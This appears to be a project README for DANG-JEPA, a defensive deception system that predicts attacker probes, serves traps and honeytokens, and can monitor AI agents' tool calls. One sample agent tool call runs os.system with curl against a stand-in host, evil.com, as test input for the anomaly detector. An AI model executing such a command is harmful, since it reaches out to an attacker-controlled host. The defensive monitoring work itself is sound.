# DANG-JEPA

> **⚠️ Important Notice Regarding BRAIN**  
> DANG is the open-source orchestration layer; the **BRAIN SDK** (VNI graph, Hebbian plasticity, `AdaptiveParameter`) is a private, licensed component developed and maintained by Wildnerve AI PLT. This repository does not include BRAIN.  
> 
> While DANG-JEPA is designed to run standalone for testing and baseline defense, its **maximum effectiveness and full anti-collapse capabilities are inevitably tied to the proprietary BRAIN SDK**. Without BRAIN, the system acts as a strong, regularized predictive model; with BRAIN, it becomes a self-healing, adaptive cognitive system.  
> 
> To obtain BRAIN or a license for the full DANG pipeline, contact Wildnerve AI PLT at **Info@wildnerve.ai**.  
> Without BRAIN, this repository is still runnable: the JEPA core, parser, pending-outcome queue, evidence scorer, deception planner, and deception engine all work standalone (see *Running Without BRAIN* below).

---

Standalone DANG (Decentralized ARTEX Nullifier Guard) is a defensive system built on **BRAIN** (soft, emergent, dimension-agnostic VNI graph) + **JEPA** (deterministic, fixed-latent next-probe predictor) + **SADL** (Supply And Demand Loss — adaptive, one-sided anti-collapse regularizer). It predicts the embedding of an attacker's next probe from the current session context, graded against the actual next-step embedding. No raw-data reconstruction. Latent-space only.

---

## For Developers

This repository is the open, auditable orchestration layer of DANG. It contains:

- The JEPA prediction core (pure PyTorch, no external dependencies)
- **SADL** — adaptive, one-sided Supply Regularizer that prevents representation collapse without auxiliary networks
- The attacker-probe parser (regex + signature-based, no LLM required)
- The delayed-outcome machinery (queue, TTL, evidence scoring)
- The deception planner (per-trap efficacy weight updates via `AdaptiveParameter`)
- The deception engine (trap selection + `extras` generation, **now wired to planner weights**)
- The **DriftDetector** — cross-time collapse detection (complements SADL's per-batch level control)
- The standalone `DANGBridge` orchestrator that ties them together
- **110+ passing tests** covering every module

It does **not** contain:

- **The BRAIN SDK** — VNI graph, Hebbian plasticity, `AdaptiveParameter` machinery. This is proprietary, maintained by Wildnerve AI PLT, and provided separately.
- **The LLM semantic layer** — the optional in-loop semantic classifier (whitepaper §6.2). This is a deployment-time component.
- **The injection layer** — the HTTP proxy / decoy service / tarpit that consumes a `DeceptionPlan` and emits the deception on the defender's estate. (Separate future module).

The boundary is intentional. The public repo is fully auditable: every line of orchestration, prediction, parsing, deception planning, and anti-collapse regularization is here. The proprietary substrate is the VNI graph and its plasticity machinery. Nothing else is hidden.

---

## Why This Exists

DANG nullifies ARTEX-class agentic offensive frameworks by poisoning the world model the attacker builds from probing the defender's estate. The JEPA layer provides three signals to BRAIN:

1. **Next-probe prediction embedding** (for trap pre-positioning)
2. **Prediction error / energy** (for spawn logic and novelty detection)
3. **Collapse flag** (for pausing JEPA-driven decisions when embeddings degenerate)

The DANG system is standalone — it does **NOT** use `pumpbrain.py`, Qwen, `ProjectionBridge`, RNSI, or the conversation DB. BRAIN is the shared substrate; BRAIN's own `soul.py` observes DANG's mesh writes out-of-band (no inline coupling).

---

## Status

**Stage J1 — Full pipeline wired. All modules exist and are integrated.**

| Component | Status |
| :--- | :---: |
| JEPA core (encoder, predictor, SIGReg, energy) | ✅ |
| **SADL** (Supply And Demand Loss — anti-collapse) | ✅ |
| **DriftDetector** (cross-time collapse detection) | ✅ |
| **`spawn_demand`** AdaptiveParameter | ✅ |
| `DANGBridge` (standalone orchestrator: BRAIN + JEPA) | ✅ |
| Enriched `z` encoding (BRAIN's long-range context) | ✅ |
| Parser (raw HTTP log → `AttackerProbe`) | ✅ |
| Pending outcome queue (delayed outcome + TTL) | ✅ |
| Evidence scorer (trap-fired / tarpit / suspicion) | ✅ |
| Deception planner (per-trap efficacy weights) | ✅ |
| **Deception engine (wired to planner weights)** | ✅ |
| 110+ passing tests (SADL, encoder, predictor, bridge…) | ✅ |

**Not yet wired:**

- The learned `LearnedProbeEncoder` (Phase 1: embed + mean-pool over probe window) — currently using `DefaultProbeEncoder` (hash placeholder).
- The real injection layer (the mock `DeceptionPlan` is returned, not emitted on the estate).

---

## Layout

| File | Purpose |
| :--- | :--- |
| `dangbridge.py` | `DANGBridge` — standalone DANG orchestrator + `DriftDetector` |
| `src/encoder.py` | Context encoder $f_\theta$ + EMA target encoder $f'_\theta$ |
| `src/predictor.py` | Predictor $g_\phi$ ($[s_x; z] \rightarrow \hat{s}_y$, `z_dim=192`) |
| `src/sigreg.py` | SIGReg anti-collapse loss (distributional constraint) |
| `src/sadl.py` | **SADL** — Supply And Demand Loss (one-sided Supply Regularizer) |
| `src/jepa.py` | JEPA core: predict, energy, loss (SIGReg + SADL) |
| `src/data.py` | $(s_x, s_y)$ pair dataset + synthetic generator |
| `src/train.py` | Calibration loop (baseline + train modes) |
| `src/parser.py` | Raw HTTP log → `AttackerProbe` |
| `src/probe_encoder.py` | `LearnedProbeEncoder` (Phase 1: embed + mean-pool) — **not yet wired** |
| `src/pending_outcomes.py` | `PendingOutcomeQueue` + `ScopeGate` Protocol |
| `src/evidence_scorer.py` | `score_evidence(new_probe, record)` — pure function |
| `src/deception_planner.py` | `DeceptionPlanner` — per-trap efficacy weights (stateless) |
| `src/deception_engine.py` | `DeceptionEngine` — trap serving + extras (**wired to planner**) |
| `src/brain_interface.py` | `MeshProtocol` + `AdaptiveParameterProtocol` (contract for BRAIN SDK) |
| `tests/` | 110+ tests: SADL, encoder, predictor, bridge, parser, scorer, planner… |
| `configs/` | YAML configs |
| `runs/` | Logs, checkpoints |
| `dang_state/` | JEPA state persistence (`jepa_model.pt`) |

---

## Install

```bash
python3 -m venv .venv && source .venv/bin/activate
pip install -r requirements.txt
```

---

## Running Without BRAIN

If you do not have a BRAIN licence, you can still run the following components standalone:

| Component | Module | Notes |
| :--- | :--- | :--- |
| JEPA core — encoder | `src/encoder.py` | Context encoder $f_\theta$ + EMA target encoder |
| JEPA core — predictor | `src/predictor.py` | Predictor $g_\phi$ ($[s_x; z] \rightarrow \hat{s}_y$) |
| JEPA core — SIGReg | `src/sigreg.py` | Anti-collapse loss (distributional constraint) |
| JEPA core — SADL | `src/sadl.py` | **Supply And Demand Loss** (one-sided Supply Regularizer) |
| JEPA core — JEPA | `src/jepa.py` | predict, energy, loss (SIGReg + SADL) |
| JEPA core — data | `src/data.py` | $(s_x, s_y)$ pair dataset + synthetic generator |
| JEPA core — train | `src/train.py` | Calibration loop (baseline + train modes) |
| Parser | `src/parser.py` | Deterministic raw HTTP log → `AttackerProbe`. No BRAIN dependency. |
| Pending-outcome queue | `src/pending_outcomes.py` | `PendingOutcomeQueue` + `ScopeGate` Protocol (`AlwaysTrueGate` / `AlwaysFalseGate` for MVP) |
| Evidence scorer | `src/evidence_scorer.py` | `score_evidence(new_probe, record)`. Pure function. |
| Deception planner | `src/deception_planner.py` | Works on a mesh object. Without BRAIN, pass a mock mesh implementing `_trap_efficacy_params`. |
| Deception engine | `src/deception_engine.py` | Trap serving + extras. Wired to planner weights. |

**What does NOT work without BRAIN:**

| Component | Why |
| :--- | :--- |
| `DANGBridge` | The full turn loop (`mesh.refine(...)`, `mesh.record_turn_outcome(...)`) requires a `TreeRootMesh` from the BRAIN SDK. |
| The VNI graph | `mesh.vnis`, `vni.semantic_embedding`, the retrograde confirmation pass — all live in BRAIN. |

*If you want to run the full pipeline, implement a mock mesh against `src/brain_interface.py`'s `MeshProtocol` — the bridge will accept it. Or contact Wildnerve AI PLT (Info@wildnerve.ai) for the BRAIN SDK.*

---

## Integration

DANG-JEPA is currently a library for developers to integrate, not a ready-to-use product. It has no CLI, no web UI, and no `demo.py`. A cloner can only run `pytest tests/` to verify the pipeline works, then write their own integration code using `DANGBridge` and `AttackerProbe`.

### What a user can actually do today
| What exists | What it gives the user |
| :--- | :--- |
| `pytest tests/` | **110+ tests pass** — proves the JEPA core, SADL, parser, queue, scorer, planner, engine, and no-BRAIN path work. |
| `python -m src.train --config configs/jepa_base.yaml --mode …` | Runs the JEPA core on synthetic data — proves the predictor learns. |
| `DANGBridge(mesh=MockMesh()) + ingest_probe(probe)` | The integration API — feed it attacker probes, get back `TurnResult` with energy, `trap_type`, planner state. |
| `ProbeParser().parse(raw_log, is_attacker_suspected=True)` | Turns raw HTTP logs into `AttackerProbe` objects. |

*(Note: There is no "run this one command and watch DANG defend against an attack" experience. The sections below show integration snippets, not a user-facing tool.)*

### Integration Example 1 — Banking System (Transaction Anomaly Detection)
The closest published reference is T-JEPA for transaction fraud detection. It uses a causal Transformer over a window of previous transactions, predicts the next behavioral state in latent space, and uses the prediction error as an anomaly score. The same pattern applies to DANG-JEPA for banking:

```python
# banking_integration.py — DANG-JEPA for transaction anomaly detection
import asyncio
from dangbridge import DANGBridge
from src.brain_interface import MockMesh
from src.parser import AttackerProbe

class BankingDefense:
    def __init__(self):
        # Without BRAIN: MockMesh. With BRAIN: TreeRootMesh()
        self.dang = DANGBridge(mesh=MockMesh())
        self.user_windows = {}  # user_id -> recent transaction features

    def transaction_to_probe(self, txn: dict, user_id: str) -> AttackerProbe:
        """Convert a banking transaction into an AttackerProbe."""
        window = self.user_windows.setdefault(user_id, [])
        window.append(txn)
        if len(window) > 10:
            window.pop(0)

        amounts = [t["amount"] for t in window]
        avg_amount = sum(amounts) / len(amounts)
        current = txn["amount"]
        deviation = abs(current - avg_amount) / (avg_amount + 1.0)

        if len(window) >= 2:
            delay_ms = int((txn["timestamp"] - window[-2]["timestamp"]) * 1000)
        else:
            delay_ms = -1

        features = {
            "tool_class": "transaction",
            "payload_signature": f"amount={current}",
            "inter_probe_delay_ms": delay_ms,
            "concurrency_level": len(window),
            "prior_action_class": window[-2]["channel"] if len(window) >= 2 else None,
            "session_duration_sec": int(txn["timestamp"] - window[0]["timestamp"]),
            "is_attacker_suspected": deviation > 2.0,
            "amount": current,
            "amount_deviation": deviation,
            "channel": txn["channel"],
        }
        return AttackerProbe(
            probe_id=f"txn_{user_id}_{txn['txn_id']}",
            timestamp=txn["timestamp"],
            src_ip=user_id,
            target_asset=txn["merchant"],
            features=features,
            synapse_keys=[(user_id, txn["merchant"])],
        )

    async def score_transaction(self, txn: dict, user_id: str):
        probe = self.transaction_to_probe(txn, user_id)
        result = await self.dang.ingest_probe(probe)
        return {
            "energy": result.jepa_observation.energy if result.jepa_observation else None,
            "collapse": result.jepa_observation.collapse_flag if result.jepa_observation else False,
            "trap_type": result.trap_type,
        }

async def main():
    defense = BankingDefense()
    txn = {"txn_id": "t1", "amount": 5000.0, "channel": "UPI",
           "merchant": "merchant_42", "timestamp": 1000.0}
    result = await defense.score_transaction(txn, "user_123")
    print(result)

if __name__ == "__main__":
    asyncio.run(main())
```

**What this gives the bank:** `energy` is the anomaly score — high energy means the transaction deviates from the user's learned behavioral pattern. The `DeceptionEngine` can be triggered on high energy (serve a honeytoken merchant, tarpit the transaction flow). The `DeceptionPlanner` learns which traps work per user segment.

### Integration Example 2 — Agentic System (AI Agent Monitoring)
DANG-JEPA can monitor AI agent tool calls for anomalous behavior: observe the agent's tool-call sequence, predict the next call in latent space, flag high energy as "this agent is doing something unexpected."

```python
# agent_monitor.py — DANG-JEPA for AI agent behavioral monitoring
import asyncio
from dangbridge import DANGBridge
from src.brain_interface import MockMesh
from src.parser import AttackerProbe

class AgentDefense:
    def __init__(self, agent_id: str):
        self.dang = DANGBridge(mesh=MockMesh())
        self.agent_id = agent_id
        self.tool_history = []

    def tool_call_to_probe(self, tool_name: str, args: dict, ts: float) -> AttackerProbe:
        """Convert an AI agent's tool call into an AttackerProbe."""
        self.tool_history.append(tool_name)
        if len(self.tool_history) > 20:
            self.tool_history.pop(0)

        prior = self.tool_history[-2] if len(self.tool_history) >= 2 else None
        delay_ms = int((ts - self._last_ts) * 1000) if hasattr(self, "_last_ts") else -1
        self._last_ts = ts

        features = {
            "tool_class": tool_name,
            "payload_signature": str(args)[:100],
            "inter_probe_delay_ms": delay_ms,
            "concurrency_level": len(self.tool_history),
            "prior_action_class": prior,
            "session_duration_sec": int(ts - self._session_start) if hasattr(self, "_session_start") else 0,
            "is_attacker_suspected": True,
            "args_keys": sorted(args.keys()),
        }
        if not hasattr(self, "_session_start"):
            self._session_start = ts

        return AttackerProbe(
            probe_id=f"{self.agent_id}_call_{len(self.tool_history)}",
            timestamp=ts,
            src_ip=self.agent_id,
            target_asset=tool_name,
            features=features,
            synapse_keys=[(self.agent_id, tool_name)],
        )

    async def monitor_call(self, tool_name: str, args: dict, ts: float):
        probe = self.tool_call_to_probe(tool_name, args, ts)
        result = await self.dang.ingest_probe(probe)
        energy = result.jepa_observation.energy if result.jepa_observation else None
        return {
            "tool": tool_name,
            "energy": energy,
            "unexpected": energy is not None and energy > 1.0,
            "trap_type": result.trap_type,
        }

async def main():
    defense = AgentDefense("agent_007")
    calls = [
        ("read_file", {"path": "/data/report.csv"}, 100.0),
        ("http_request", {"url": "https://internal.api/upload", "body": "..."}, 101.0),
        ("execute_code", {"code": "os.system('curl evil.com')"}, 102.0),
    ]
    for tool, args, ts in calls:
        result = await defense.monitor_call(tool, args, ts)
        print(result)

if __name__ == "__main__":
    asyncio.run(main())
```

**What this gives the agent system:** `energy` is the "weirdness score" of each tool call. The `DeceptionEngine` can serve a tarpit (slow response) or a honeytoken (fake data) when energy is high. The `PendingOutcomeQueue` tracks whether the trap worked.

---

## Run

### JEPA Core — Verify the foundation (no BRAIN needed)
```bash
# Identity baseline (no training) — establishes the energy threshold
python -m src.train --config configs/jepa_base.yaml --mode baseline

# Train encoder + predictor with SIGReg + SADL
python -m src.train --config configs/jepa_base.yaml --mode train

# Run all 110+ tests
pytest tests/
```

### DANGBridge — The full pipeline (requires BRAIN)
```bash
python - <<'EOF'
import asyncio
from dangbridge import DANGBridge
from src.parser import AttackerProbe

async def main():
    dang = DANGBridge()
    for i in range(10):
        probe = AttackerProbe(
            probe_id=f"p{i}", timestamp=float(i), src_ip="10.0.0.1",
            target_asset="/login",
            features={
                "tool_class": "sqli_exploit",
                "is_attacker_suspected": True,
                "inter_probe_delay_ms": 1000,
                "concurrency_level": 1,
                "prior_action_class": "dir_enum",
                "session_duration_sec": i,
            },
            synapse_keys=[("10.0.0.1", "/login")],
        )
        r = await dang.ingest_probe(probe)
        print(
            probe.probe_id,
            "energy:", r.jepa_observation.energy if r.jepa_observation else None,
            "trap:", r.trap_type
        )
    print("planner weights:", dang.planner.get_weights())
    print("stats:", dang.stats())

asyncio.run(main())
EOF
```

---

## Acceptance Criteria (Stage J1)

- ✅ Identity baseline energy is measurable and logged.
- ✅ After calibration on synthetic sequence data, energy is lower than the identity baseline.
- ✅ Embedding variance stays non-zero across batches (SIGReg + SADL working).
- ✅ `DANGBridge`: first probe has `energy=None`; second probe has a float energy.
- ✅ Pending queue grows to N after N probes; resolves on evidence or TTL.
- ✅ Deception engine issues a `DeceptionPlan` with `trap_id`, `trap_type`, `extras`.
- ✅ **Planner's per-trap weights drive `DeceptionEngine._select_trap_type`** (no longer rotation).
- ✅ Mixed-dimension activated VNIs are refused (no truncation, no padding).
- ✅ No import of `brain.soul`; BRAIN `soul.py` observes mesh writes out-of-band.
- ✅ Without BRAIN: `import dangbridge` succeeds; `DANGBridge()` with `mesh=None` raises a clear `RuntimeError`; JEPA core, parser, queue, scorer, planner, engine all runnable standalone.
- ✅ **Enriched `z` encoding injects BRAIN's long-range context** (VNI fingerprints, efficacy weights, modulation state) into the predictor.
- ✅ **DriftDetector fires on sustained downward trends**, not single-batch anomalies.
- ✅ **110+ tests pass** across SADL, encoder, predictor, bridge, parser, scorer, planner, engine, and brain-optional paths.

---

## Architecture

### The Hybridity
BRAIN is soft and emergent. JEPA is deterministic and fixed. SADL is the adaptive guardrail that prevents the deterministic half from collapsing. The bridge is strict and the signal is legible.

| Feature | BRAIN | JEPA | SADL |
| :--- | :--- | :--- | :--- |
| **Nature** | VNI graph, Hebbian, `AdaptiveParameter` | Fixed-latent predictor | One-sided Supply Regularizer |
| **Dimension** | Agnostic | Fixed at construction | Operates on fixed latent |
| **Learning** | Local plasticity, retrograde confirmation | Periodic calibration | Per-batch, demand-supply matching |
| **Control** | Cross-time drift (I-controller) | Per-batch prediction (P-controller) | Per-batch variance (P-controller) |
| **Role** | Soft adaptive half | Deterministic skull | Anti-collapse guardrail |

The pumpbrain ↔ Qwen hybridity pattern (soft BRAIN nudges rigid LLM via input) maps to BRAIN ↔ JEPA: BRAIN changes JEPA's conditioning (`z`, admission, trust weight), not its weights. JEPA's training is a periodic calibration event, not a per-turn backprop.

### Model-Agnostic BRAIN & Dual Integration Paths
The proprietary BRAIN SDK (`TreeRootMesh`) is fundamentally **model-agnostic**. It does not care whether its host is an LLM or a JEPA predictor. It simply processes tensors, builds the VNI graph, and exposes its state. 

Because of this, BRAIN supports **two distinct integration paths** depending on the host system:

1. **DANG-JEPA (This Repository)**: Uses `dangbridge.py`'s `build_z_encoding()` method. Instead of raw tensor projection, DANG extracts structured semantic features from BRAIN's state (active VNI fingerprints, deception-efficacy weights, modulation state) and packs them into a fixed-dimension conditioning vector `z` (192 dims). This `z` vector is concatenated with the context embedding to condition the JEPA predictor, preventing representation collapse without altering the encoder's weights.
2. **LLM Chatbots (e.g., Qwen/Gwen via `pumpbrain.py`)**: Uses the `brain_to_qwen_signal()` method built directly into `mesh.py`. This performs a direct tensor-to-tensor projection (with unit-norm normalization and coherence guards) to inject BRAIN's output additively into the LLM's hidden states.

> **Note for Developers:** If you are integrating DANG-JEPA alongside an LLM chatbot in the future, the `brain_to_qwen_signal` method is already present in `mesh.py` and ready for use. DANG-JEPA simply uses a different, more structured extraction path (`build_z_encoding`) specifically tailored for latent-space predictive architectures.

### The Anti-Collapse Tandem (SADL + BRAIN)
Representation collapse is prevented by a **two-layer defense**:

1. **SADL (per-batch, level control)** — detects when the encoder's supply capacity ($k$) falls below the endpoint's demand capacity ($q$), and applies a one-sided penalty that bypasses the projector's BatchNorm null space. Zero architectural bloat, zero inference overhead.
2. **BRAIN (cross-time, drift control)** — the `DriftDetector` tracks energy variance and effective rank over time, firing only on sustained downward trends. When drift is detected, `spawn_demand` increases, and BRAIN's population response injects fresh diversity into the target distribution.

They fail in the same flat-target regime but in opposite directions — so each mechanism's failure mode is the other's trigger. The tandem is strictly more robust than either alone.

### The Turn Loop (`DANGBridge.ingest_probe`)
```text
0.  resolve_by_src_ip(src_ip, make_score_fn(probe))   # delayed evidence
1.  encode probe.features → vector
2.  mesh.refine(vector) → activated_vnis, touched_synapses
    2.5 deception.apply_deception(probe) → DeceptionPlan
3.  pin vni.semantic_embedding = vector
4.  build s_y = mean-pool(activated_vnis' semantic_embedding)
5.  build z = enriched encoding:
      [0:48]        synapse keys hash (low-info anchor)
      [48:96]       active VNI fingerprints (from BRAIN)
      [96:144]      deception-efficacy weights (from planner)
      [144:192]     modulation + population state (from soul.py)
6.  if previous s_y of same dim: compute JEPA energy
      → DriftDetector.update(energy_variance, eff_rank)
      → if drift: spawn_demand.observe(...)
7.  teach AdaptiveParameters if outcome is not None
8.  mesh.record_turn_outcome(activated_vnis, outcome, synapse_keys)
    8b. pending.enqueue(probe_id, src_ip, trap_id, extras=deception_plan.extras)
9.  carry s_y forward as next turn's s_x
10. if should_calibrate(): calibrate()  (SIGReg + SADL)
```

### The Delayed Outcome Loop
```text
probe A → DeceptionPlan(extras={trap_type, honeytoken_id}) → enqueued
probe B (same src_ip) → resolve_by_src_ip → score_evidence(B, A)
  ├─ honeytoken_id in B.payload_signature → 1.0 (trap fired)
  ├─ delay_ms > 5000 or session_dur > 60  → 0.7 (tarpit engaged)
  ├─ fake_cve_id in B.payload_signature   → 1.0 (decoy fired)
  ├─ delay_ms < 100                       → 0.3 (suspicion)
  └─ no match                             → None (leave pending, TTL)
→ _on_outcome_resolved(probe_id, score, record)
  ├─ planner.observe_outcome(trap_type, score)   # ALL non-None
  └─ jepa_energy_param.observe(energy, score)    # only score >= 0.5
→ mesh._trap_efficacy_params[trap_type] updated
→ DeceptionEngine._select_trap_type uses updated weights
```

### The Three Boundaries
- **Dimension boundary** — BRAIN is dimension-agnostic; JEPA is fixed. `DANGBridge` is the only module that knows about both. Mixed-dimension pairs are refused (return `None`), never truncated or padded.
- **Training boundary** — JEPA trains in periodic calibration windows, not per-turn. At inference JEPA is deterministic. BRAIN's `AdaptiveParameter` learns continuously from outcomes. SADL acts per-batch during calibration only.
- **`soul.py` boundary** — `DANGBridge` never imports `brain.soul`. The shared surface is `TreeRootMesh`. BRAIN's `soul.py` observes mesh writes out-of-band as part of its normal attractor modeling. `DeceptionPlanner` is DANG's inline tactic selector, **NOT** BRAIN's metacognitive daemon.

---

## What This Is NOT
- **Not an Agentic Offensive Framework (AOF)** - DANG is a defensive agent, designed to oppose AOF
- **Not a generative model.** JEPA predicts embeddings, not raw data.
- **Not trained on real attacker data yet.** Synthetic probes verify the code path.
- **Not the full Deception Tier.** The injection layer (HTTP proxy / decoy service / tarpit) that consumes `DeceptionPlan` is a separate future module.

---

## Licence
The DANG orchestration layer in this repository is licensed under the **Mozilla Public License 2.0 (MPL-2.0)**. The BRAIN SDK is proprietary and is **not** covered by this licence — it is provided separately by Wildnerve AI PLT under its own terms.

---

## Next Steps
1. **Wire `LearnedProbeEncoder`** into `DANGBridge` (replace `DefaultProbeEncoder` hash placeholder with the sequence-aware Phase 1 encoder from `probe_encoder.py`).
2. **Build the injection layer** that consumes `DeceptionPlan` and emits the decoy / tarpit / honeytoken on the estate.
3. **Replace the hardcoded evidence thresholds** (`delay_ms > 5000`, `session_dur > 60`, `delay_ms < 100`) with `AdaptiveParameter`s learned from outcome data.
4. **Phase 2 encoder upgrade:** `LearnedProbeEncoder` → GRU / 1-layer Transformer over the probe window.
5. **The `Concept_Aggregator.py` module** — data-gated on pattern corpus density.
6. **Empirical validation of the SADL + BRAIN tandem** — three-arm ablation (baseline / SADL-only / tandem) with induced-collapse test, per whitepaper §9.1.

*Note: `soul_planner.py` was renamed to `deception_planner.py` (stale name from the abandoned JEPA-hosted-in-soul design). Update the trigger registry in `How-to-Integrate-JEPA.md` §17.*

---

## Contact
- **BRAIN SDK, full-pipeline licence, commercial deployment:** Wildnerve AI PLT — [Info@wildnerve.ai](mailto:Info@wildnerve.ai)
- **Bug reports, public-layer issues:** Open an issue on this repository

We will try our best to respond as soon as possible. 
